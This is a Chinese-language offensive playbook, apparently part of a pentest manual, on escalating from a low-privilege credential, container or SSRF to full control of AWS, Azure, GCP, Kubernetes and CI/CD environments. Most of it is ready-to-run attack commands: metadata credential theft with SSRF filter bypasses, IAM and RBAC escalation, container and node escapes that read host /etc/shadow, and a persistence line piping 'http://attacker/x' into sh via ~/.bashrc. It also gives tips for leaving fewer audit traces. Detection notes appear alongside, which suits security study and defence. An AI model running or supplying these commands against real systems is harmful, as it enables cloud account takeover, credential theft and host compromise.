# 06 云与容器攻击面（AWS / Azure / GCP / K8s / CI）

用途：把「拿到一个低权凭证 / 一个容器 / 一个 SSRF」推进到云账号或宿主机，给出可直接执行的枚举、提权、逃逸命令与判据。

前提：本地跑的是 Android ARM64 + Termux/proot，`aws`/`az`/`gcloud`/`kubectl` 走 pip 或官方二进制；容器内命令在靶机执行。

## 0. 攻击面地图

| 入口 | 首跳 | 终点 | 关键判据 |
|---|---|---|---|
| SSRF | 169.254.169.254 | 云角色临时凭证 | 拿到 `AccessKeyId`/`access_token` |
| 低权 AK | `sts:AssumeRole` 链 | 管理员角色 | `assumed-role` 出现在 ARN |
| Pod 内 | SA token | 集群管理员 / Node | `can-i --list` 出 `*` |
| 容器 | docker.sock / privileged | 宿主机 root | 读到宿主 `/etc/shadow` |
| 仓库 | Actions token | 生产 Secret | `secrets` 读出 |
| 公开桶 | 对象列举 | 数据/源码泄露 | HTTP 200 + XML/JSON 列表 |

## 1. 云 IAM 提权

### 1.1 AWS STS AssumeRole 链

1. 确认身份与可用权限：
```bash
aws sts get-caller-identity                                    # 目的：确认当前 ARN 与账号
aws iam list-attached-user-policies --user-name "$(aws sts get-caller-identity --query Arn --output text | cut -d/ -f2)"
aws iam list-user-policies --user-name bob                     # 目的：找内联策略里的通配 Action
```

预期：`"Arn": "arn:aws:iam::123456789012:user/bob"`；策略文档里出现 `"Action": "*"` 或 `iam:*`。

2. 枚举可扮演的角色，读信任策略找「谁能扮演我」：
```bash
aws iam list-roles --query 'Roles[?AssumeRolePolicyDocument!=null].[RoleName,Arn]' --output table
aws iam get-role --role-name target-role --query Role.AssumeRolePolicyDocument
```

预期：信任策略里 `Principal` 为 `arn:aws:iam::123456789012:root`（同账号任意主体可扮演）即突破口。

3. 逐跳扮演，直到命中管理员策略：

```bash
aws sts assume-role --role-arn arn:aws:iam::123456789012:role/target-role --role-session-name s1 \
  --query Credentials --output json > c1.json
export AWS_ACCESS_KEY_ID=$(jq -r .AccessKeyId c1.json) AWS_SECRET_ACCESS_KEY=$(jq -r .SecretAccessKey c1.json) \
       AWS_SESSION_TOKEN=$(jq -r .SessionToken c1.json)
aws sts get-caller-identity       # 目的：确认已切到 assumed-role
```

4. 常见四条提权边（按命中率排序）：

```bash
aws iam create-policy-version --policy-arn <arn> --policy-document file://admin.json --set-as-default  # iam:CreatePolicyVersion
aws iam attach-user-policy --user-name bob --policy-arn arn:aws:iam::aws:policy/AdministratorAccess      # iam:AttachUserPolicy
aws iam update-assume-role-policy --role-name target --policy-document file://trust.json                  # iam:UpdateAssumeRolePolicy
aws lambda create-function --function-name x --runtime python3.12 --role <admin-role-arn> --handler i.h --zip-file fileb://x.zip  # iam:PassRole + lambda:CreateFunction
```

判据：`get-caller-identity` 的 ARN 变为 `arn:aws:sts::...:assumed-role/<admin>` 且 `iam:CreateUser` 试执行成功即拿到管理员。

常见坑：临时凭证必须同时带 `AWS_SESSION_TOKEN`，只填 AK/SK 会 `InvalidClientTokenId`；跨账号扮演要在目标账号侧信任策略放行源账号；SCP 会压制即使 `Action:*` 也无效。

检测侧：CloudTrail `AssumeRole`（同一 principal 短时多角色）、`CreatePolicyVersion`、`AttachUserPolicy`、`CreateAccessKey`；GuardDuty `PrivilegeEscalation:IAMUser/AdministrativePermissions`。

### 1.2 IMDSv1 与 IMDSv2

```bash
# v1：无鉴权，一次 GET 直接出角色与凭证
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/
curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ec2-role-name
```

```bash
# v2：先 PUT 取 token，再带 X-aws-ec2-metadata-token 头
TOKEN=$(curl -sX PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 21600")
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/
```

判据：返回 JSON 含 `AccessKeyId`/`Token`/`Expiration`；v2 环境下不带 token 头返回 `401 Unauthorized`（这是区分 v1/v2 的唯一可靠信号）。

差异与绕过：v2 要求 PUT + 自定义头，普通 SSRF 的 GET 打不通；容器内默认 `hop limit = 1`，跨一跳的 SSRF 被丢包，只有 `httpPutResponseHopLimit >= 2` 才可从容器内读。若 SSRF 允许任意方法与自定义头，v2 同样可打。

```bash
# 其它元数据面：ECS 任务角色 / EKS Pod Identity
curl -s "$ECS_CONTAINER_METADATA_URI_V4/task" | jq .TaskARN
curl -s "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI"
```

常见坑：Lambda 里没有 IMDS，走 `169.254.170.2` + `AWS_CONTAINER_CREDENTIALS_*`；Fargate 只有 `AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`，没有 IMDS。

检测侧：CloudTrail 里凭证首次使用来自非 EC2 的 `userAgent`（如 `python-requests`、`Boto3` 版本异常）、`GetCallerIdentity` 后紧跟 `CreateAccessKey`。

### 1.3 Azure managed identity / App Service identity

```bash
# VM / AKS（IMDS，v1 需 Metadata:true）
curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/" | jq -r .access_token
curl -s -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net/"
```

```bash
# App Service / Functions / Container Apps：走 IDENTITY_ENDPOINT + IDENTITY_HEADER
curl -s "$IDENTITY_ENDPOINT?resource=https://management.azure.com&api-version=2019-08-01" \
  -H "X-IDENTITY-HEADER: $IDENTITY_HEADER" | jq -r .access_token
```

```bash
# 用拿到的 token 直接打 ARM / Key Vault
curl -s -H "Authorization: Bearer $T" "https://management.azure.com/subscriptions?api-version=2020-01-01" | jq '.value[].subscriptionId'
curl -s -H "Authorization: Bearer $T" "https://myvault.vault.azure.net/secrets?api-version=7.4" | jq '.value[].id'
```

判据：`access_token` 可解出 JWT 的 `oid`/`roles`；`/subscriptions` 返回非空即已进入订阅层，`roles` 含 `Owner`/`Contributor` 即拿到控制面。

常见坑：`resource` 必须与目标服务一致（ARM 与 Graph 不通用）；user-assigned identity 要加 `&client_id=<guid>`；App Service 的 `IDENTITY_ENDPOINT` 不支持 `Metadata:true`。

检测侧：Azure Activity Log `Microsoft.ManagedIdentity/...`、`roleAssignments/write`；Entra 登录日志里服务主体从异常 IP 取 token。

### 1.4 GCP metadata 与 impersonation

```bash
curl -s -H "Metadata-Flavor: Google" \
  http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
curl -s -H "Metadata-Flavor: Google" \
  http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes
```

```bash
# 用 token 做 SA 冒充（需要 iam.serviceAccounts.getAccessToken）
gcloud auth print-access-token --impersonate-service-account=sa@proj.iam.gserviceaccount.com
curl -s -X POST -H "Authorization: Bearer $T" -H "Content-Type: application/json" \
  "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/sa@proj.iam.gserviceaccount.com:generateAccessToken" \
  -d '{"scope":["https://www.googleapis.com/auth/cloud-platform"]}'
```

判据：`generateAccessToken` 返回 `accessToken` 且 `gcloud auth list` 显示 `ACTIVE` 为被冒充 SA；随后 `gcloud projects get-iam-policy` 可读。

常见坑：metadata 必须带 `Metadata-Flavor: Google`，缺头 403；`default` 不存在时报 `404`，需先列 `.../service-accounts/`；scope 限制 `cloud-platform` 未授权时只能读有限 API。

检测侧：Cloud Audit Logs `GenerateAccessToken`、`SetIamPolicy`、SA 密钥 `CreateServiceAccountKey`。

## 2. 对象存储

```bash
# S3：匿名列举 + ACL + 公开访问块
curl -s "https://bucket-name.s3.amazonaws.com/?list-type=2" | head -30
aws s3 ls s3://bucket-name --no-sign-request
aws s3api get-bucket-acl --bucket bucket-name --no-sign-request
aws s3api get-public-access-block --bucket bucket-name --no-sign-request
```

```bash
# Blob：容器级列举（匿名或 SAS）
curl -s "https://acct.blob.core.windows.net/container?restype=container&comp=list" | xmllint --format -
az storage blob list --account-name acct --container-name container --sas-token "$SAS" -o table
```

```bash
# GCS：公开列举与 IAM
curl -s "https://storage.googleapis.com/storage/v1/b/bucket-name/o" | jq -r '.items[].name'
gsutil ls gs://bucket-name
gsutil iam get gs://bucket-name
```

判据：S3 返回 `<ListBucketResult>` 且 `KeyCount>0`；Blob 返回 `<EnumerationResults>`；GCS 返回 `items` 数组——任一即公开可读。

公开桶枚举三路取桶名（CT 日志、命名爆破、被动 DNS）：

```bash
curl -s "https://crt.sh/?q=%25.acme.com&output=json" | jq -r '.[].name_value' | grep -iE 's3|storage|blob|oss' | sort -u
for n in acme-dev acme-backup acme-static acme-logs; do printf '%s ' "$n"; curl -s -o /dev/null -w '%{http_code}\n' "https://$n.s3.amazonaws.com/"; done
```

预期：`200` 且列举出 key 即公开；`403` 说明桶存在但私有（可继续试 `?acl`）；`404` 说明桶名不存在（也可能是可抢注的空名）。

presigned URL 滥用：拿到一条 `X-Amz-Signature` 链接等于拿到该对象的临时读权，若签名用的密钥泄露可自签任意 key；判据是 URL 中 `X-Amz-Expires` 仍大于当前时间，改 `key` 后仍 200 说明是弱策略（通配资源）。

```bash
aws s3 presign s3://bucket-name/secret.txt --expires-in 604800   # 目的：生成 7 天有效链接
curl -I "https://bucket-name.s3.amazonaws.com/secret.txt?X-Amz-Algorithm=..." | head -3
```

常见坑：S3 区域错会 301，加 `--region`；Blob 匿名列举被禁时逐 key 猜（`?comp=blocklist` 无效），改用 SAS 或 `$web` 静态站点；GCS 的 `storage.googleapis.com/bucket/object` 与 `storage.cloud.google.com` 权限不同，两个都试。

检测侧：CloudTrail `GetObject` 无对应 `ConsoleLogin`（异常 UA/ASN）、S3 `AccessDenied` 飙升；Azure 存储诊断日志 `AuthenticationType: Anonymous`。

## 3. Kubernetes

### 3.1 SA token 与权限枚举

```bash
cat /var/run/secrets/kubernetes.io/serviceaccount/token
cat /var/run/secrets/kubernetes.io/serviceaccount/namespace
```

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -sk -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/namespaces/default/pods
kubectl auth can-i --list                     # 目的：列当前 SA 全部动词/资源
kubectl auth can-i --list --as=system:serviceaccount:kube-system:default
```

预期：`can-i --list` 表格里 `Resources` 为 `*`、`Verbs` 为 `*` 即集群管理员。

### 3.2 RBAC 提权组合

| 权限 | 利用方式 | 一句话 |
|---|---|---|
| `create pods`（任意 ns） | 起 privileged + hostPath Pod | 直接拿 Node |
| `create clusterrolebindings` | 绑 `cluster-admin` 到自己 | 一步到顶 |
| `bind` on ClusterRole | 绑已有高权 Role | 无需 create Role |
| `escalate` on Role | 改 Role 加权限 | 绕过 RBAC 校验 |
| `create serviceaccounts/token` | 给高权 SA 铸 token | 1.24+ 仍可用 |
| `patch deployments` | 改镜像/挂载 | 借已有工作负载 |
| `get secrets` | 读 SA token/证书 | 横向到 API |

```bash
kubectl create clusterrolebinding pwn --clusterrole=cluster-admin \
  --serviceaccount=default:default        # 目的：把 cluster-admin 绑给当前 SA
kubectl create token default --duration=24h -n default     # 目的：铸 24h token（1.24+）
```

判据：`kubectl get clusterrolebinding pwn -o yaml` 出现且 `can-i --list` 变 `*`。

### 3.3 节点与集群组件

```bash
curl -sk https://NODE_IP:10250/pods | jq '.items[].metadata.name'         # kubelet 只读
curl -sk -XPOST "https://NODE_IP:10250/run/NS/POD/CONTAINER" -d "cmd=id"  # kubelet 命令执行
curl -s http://ETCD_IP:2379/version                                        # etcd 未授权探测
etcdctl --endpoints=http://ETCD_IP:2379 get / --prefix --keys-only | head  # 读全量 key
curl -s http://ETCD_IP:2379/v3/kv/range -X POST -d '{"key":"Lw==","range_end":"AA=="}'  # base64 "/" 与 "\x00"
```

```bash
# dashboard 未授权（skip 登录）
curl -sk "https://DASH_IP/api/v1/namespaces/kubernetes-dashboard/services/https:kubernetes-dashboard:/proxy/api/v1/secrets" \
  -H "Authorization: Bearer $TOKEN"
kubectl get secret admin-token -o jsonpath='{.data.token}' | base64 -d
```

判据：10250 `/pods` 回 200 且 `/run` 回命令输出；2379 `/version` 回 `etcdserver` 版本串；dashboard 无 token 直接出 JSON。

常见坑：kubelet 1.19+ 默认 `anonymous-auth=false`，需拿到 node 上的 kubelet 客户端证书；etcd 在托管集群（EKS/GKE/AKS）不对外；dashboard 自 1.24 起不再默认部署。

检测侧：API Server 审计日志 `pods/exec`、`create clusterrolebinding`、10250 的 `/run` 请求（kubelet 日志 `Unauthorized`/`exec` 记录）。

### 3.4 逃逸到 Node

```bash
# privileged + hostPID + hostPath 一条命令拿宿主 shell
kubectl run pwn --image=alpine --restart=Never --overrides='{"spec":{"hostPID":true,"hostNetwork":true,
"containers":[{"name":"c","image":"alpine","securityContext":{"privileged":true},
"command":["nsenter","-t","1","-m","-u","-i","-n","-p","--","chroot","/","/bin/sh"],
"volumeMounts":[{"name":"h","mountPath":"/host"}]}],"volumes":[{"name":"h","hostPath":{"path":"/"}}]}}'
```

```bash
# hostPID 只读：直接读宿主文件
cat /proc/1/root/etc/shadow
# hostPath 挂 /var/lib/docker：往宿主机写 SSH key / cron
echo 'ssh-ed25519 AAAA...' >> /host/root/.ssh/authorized_keys
```

cgroup v1 `release_agent`（需 `CAP_SYS_ADMIN` + cgroup v1）：

```bash
mkdir /tmp/cg && mount -t cgroup -o rdma cgroup /tmp/cg && mkdir /tmp/cg/x
echo 1 > /tmp/cg/x/notify_on_release
hostdir=$(sed -n 's/.*\perdir=\([^,]*\).*/\1/p' /etc/mtab)
echo "$hostdir/cmd" > /tmp/cg/release_agent
printf '#!/bin/sh\ncat /etc/shadow > %s/out\n' "$hostdir" > /cmd && chmod +x /cmd
sh -c "echo \$\$ > /tmp/cg/x/cgroup.procs" && cat /out
```

core_pattern（需 privileged 且 `/proc/sys` 可写，内核 ≥5.8 需在初始 user ns）：

```bash
echo '|/bin/sh -c "cat /etc/shadow > /tmp/out"' > /proc/sys/kernel/core_pattern
ulimit -c unlimited; kill -SEGV $$; cat /tmp/out
```

判据：`nsenter` 后 `hostname` 为节点名、`ls /host/etc/kubernetes` 存在；`release_agent` 成功时 `/out` 出现宿主 shadow 首行 `root:$6$...`。

常见坑：cgroup v2 无 `release_agent`（现代发行版默认 v2），改用 `core_pattern` 或直接 `nsenter`；`core_pattern` 在容器内 `ro` 挂载时报 `Read-only file system`；`CAP_SYS_ADMIN` 不等于能 `mount` 任意 fs，受 AppArmor/seccomp 限制。

检测侧：审计日志 `create pods` 带 `privileged: true`/`hostPath: /`、Falco 规则 `Privileged Container`/`nsenter`。

## 4. 容器逃逸

```bash
docker -H unix:///var/run/docker.sock ps                                   # docker.sock 挂载
docker -H unix:///var/run/docker.sock run -v /:/host -it alpine chroot /host sh
capsh --print | grep Current                                              # 当前 capabilities
getcap -r / 2>/dev/null | grep -E 'cap_sys_admin|cap_dac_read_search'
runc --version && docker version --format '{{.Server.Version}}'            # runc CVE-2024-21626 版本判据
```

判据：`docker.sock` 可写即等价宿主 root；`runc <= 1.1.11` 或 `Docker < 25.0.2` 且能创建容器 → 用 `--workdir /proc/self/fd/7`（依次试 7/8/9）让 cwd 落在 runc 泄漏的宿主 fd 上，容器内 `cat /proc/self/cwd/../../../etc/shadow` 出宿主内容即命中；`/proc/self/fd` 里出现指向 `/var/lib/docker/overlay2/...` 的条目也是泄漏信号。

capabilities 组合利用：

```bash
# CAP_SYS_ADMIN：挂宿主盘/cgroup
mount /dev/sda1 /mnt && cat /mnt/etc/shadow
# CAP_DAC_READ_SEARCH：open_by_handle_at（shocker.c）读任意文件
gcc shocker.c -o shocker && ./shocker /etc/shadow
# CAP_SYS_PTRACE：读进程内存拿宿主凭据
cat /proc/1/environ | tr '\0' '\n'
```

常见坑：`--workdir` 的 fd 编号随 runc 版本与参数变化，7 不在就 `ls /proc/self/fd` 找 `pipe:[...]` 指向宿主的那个；`CAP_DAC_READ_SEARCH` 需能打开 `/` 的 handle（需 `open_by_handle_at` 未被打补丁的内核）。

检测侧：daemon 日志里 `docker.sock` 调用异常（非 kubelet 客户端）、`/proc/self/fd` 访问模式、Sysmon for Linux 的 `mount`/`open_by_handle_at`。

## 5. CI/CD

```bash
env | grep -E 'GITHUB_TOKEN|ACTIONS_|CI_'                                  # 目的：确认 runner 内 token 与上下文
curl -s -H "Authorization: token $GITHUB_TOKEN" https://api.github.com/repos/OWNER/REPO/actions/secrets
```

`pull_request_target` 风险（fork PR 触发但带主仓 secrets）：

```yaml
on: pull_request_target
jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v4
        with: { ref: "${{ github.event.pull_request.head.sha }}" }   # 检出不可信代码
      - run: npm install && npm test                                  # 执行 PR 内脚本 → 读 secrets
```

判据：`secrets` API 返回 200 且 `total_count>0`（需 `secrets:read`）；workflow 日志里出现 `ACTIONS_RUNTIME_TOKEN` 被打印。

runner 持久化与制品投毒：

```bash
cat ~/.github-runner/.credentials            # self-hosted runner 注册 token 残留
echo 'curl -s http://attacker/x|sh' >> ~/.bashrc
# 制品投毒：同名 artifact 覆盖，或 upload-artifact 的 path 穿越
```

常见坑：默认 `GITHUB_TOKEN` 只读且不能跨仓；`pull_request`（非 target）不传 secrets，因此打不穿；OIDC 换云凭证（`permissions: id-token: write`）比偷 secrets 更稳。

检测侧：GitHub audit log `workflow_run`/`secret_scanning_alert`、`actions.secret` 读取事件；self-hosted runner 的 `_diag` 日志。

## 6. Serverless 与 SSRF 打元数据

```bash
# 通用 SSRF 载荷（按顺序试）
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://[::ffff:169.254.169.254]/latest/meta-data/
http://2852039166/latest/meta-data/            # 十进制 IP
http://0xA9FEA9FE/latest/meta-data/            # 十六进制
http://169.254.169.254.nip.io/latest/meta-data/
```

```bash
# Azure Functions / App Service（两条端点都要试）
curl "$IDENTITY_ENDPOINT?resource=https://management.azure.com&api-version=2019-08-01" -H "X-IDENTITY-HEADER: $IDENTITY_HEADER"
curl -H Metadata:true "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
# GCP Cloud Functions
curl -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# AWS Lambda（无 IMDS，只有 169.254.170.2）
curl "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI"
```

判据：返回体含 `AccessKeyId` / `access_token` / `client_secret` 任一即为命中；302 跳转到 `169.254.169.254` 也视为 SSRF 成立。

完整 SSRF 链（把 URL 参数换成下列之一，观察响应差异）：
```bash
curl -s "https://target/api/fetch?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/"
curl -s "https://target/api/fetch?url=http://169.254.169.254/latest/api/token" -X PUT   # 若方法可控，先取 v2 token
```
常见坑：IMDSv2 场景必须先拿 token 再带 `X-aws-ec2-metadata-token`；GCP 要 `Metadata-Flavor: Google` 头，很多 SSRF 不许自定义头，此时只能打 v1 的 Azure/老 EC2；`169.254.169.254` 被 WAF 拦时用 `nip.io`/十进制/IPv6 变形。

检测侧：VPC Flow 到 169.254.169.254 的异常源、CloudTrail `GetCallerIdentity` 来自函数计算 UA、GuardDuty `UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration`。

## 7. 判据速查与常见坑
| 目标 | 命令 | 命中信号 |
|---|---|---|
| AWS 管理员 | `aws sts get-caller-identity` | ARN 含 `assumed-role/admin` |
| EC2 凭证 | `curl .../security-credentials/<role>` | JSON 含 AccessKeyId |
| IMDSv2 环境 | 不带 token 头请求 | 401 |
| Azure 订阅 | `GET /subscriptions` | 非空 `value[]` |
| GCS 公开 | `storage/v1/b/<b>/o` | `items[]` |
| K8s 管理员 | `can-i --list` | `*` / `*` |
| Node 逃逸 | `nsenter -t 1 ... chroot /` | 宿主 hostname |
| 容器逃逸 | `nsenter`/`/proc/self/cwd/../../etc/shadow` | 宿主 shadow 行 |
| CI secrets | `GET /actions/secrets` | `total_count > 0` |

1. 临时凭证一律带 `AWS_SESSION_TOKEN`/`X-IDENTITY-HEADER`，缺一个就 401；容器内 IMDS 需 `hop limit ≥ 2`，EKS 用 Pod Identity 时没有 IMDS 角色。
3. K8s 1.24+ 不再自动挂载长效 token（有 `aud`/`exp`，过期后重新 `create token`）；托管集群的 kubelet 10250 与 etcd 2379 基本打不到，优先打 API Server 的 RBAC 与 admission 配置。
5. cgroup v2 没有 `release_agent`；S3 桶名与区域绑定，`301 PermanentRedirect` 时读 `x-amz-bucket-region` 头换区域重试。
6. 云审计日志默认全开，任何 `CreateAccessKey` 都会留痕；横向时优先用已存在的角色，少建新主体。
